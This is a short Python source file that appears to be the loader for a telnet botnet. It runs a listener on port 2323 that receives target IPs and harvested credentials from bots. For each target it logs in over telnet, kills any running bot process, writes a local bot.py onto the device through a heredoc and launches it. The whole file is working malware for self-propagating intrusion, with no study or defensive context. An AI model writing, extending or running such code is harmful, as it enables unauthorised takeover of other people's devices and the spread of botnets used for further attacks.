import threading
import telnetlib
import socket

TIMEOUT_SEC = 1

def load_bot_program_into(target_ip: str, username: str, password: str):
    try:
        tn = telnetlib.Telnet(target_ip, timeout=TIMEOUT_SEC)
    except (TimeoutError, ConnectionRefusedError):
        print(f"{target_ip} doesn't open telnet service.")
        return
    except:
        raise

    print(tn.read_until(b"login:", timeout=TIMEOUT_SEC).decode())
    tn.write(f"{username}\n".encode())
    print(tn.read_until(b"Password: ", timeout=TIMEOUT_SEC).decode())
    tn.write(f"{password}\n".encode())

    tn.read_until(b"Welcome", timeout=TIMEOUT_SEC)
    tn.read_until(b"$", timeout=TIMEOUT_SEC)

    tn.write(b"ps aux | grep bot.py | grep -v grep | awk '{ print \"kill -9\", $2 }' | sh\n")

    with open("/root/bot.py", "rb") as f:
        bot_script_content = f.read()
        tn.write(b"cat << 'EOF' > ./bot.py\n")
        tn.write(bot_script_content + b"\n")
        tn.write(b"EOF\n")
        tn.write(b"python3 ./bot.py\n")
    
    tn.close()

    print("write completed.")

def process_reports_from(client_socket: socket.socket):
    while True:    
        raw_report = client_socket.recv(1024).decode()

        if not raw_report:
            break
    
        target_ip, credential = raw_report.split(" ")
        username, password = credential.split(":")

        load_bot_program_into(target_ip, username, password)

    print("Terminated connection to bot")

if __name__ == "__main__":
    server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server_socket.bind((socket.gethostname(), 2323))
    server_socket.listen()

    while True:
        client_socket, _ = server_socket.accept()
        threading.Thread(target=process_reports_from, args=[client_socket]).start()
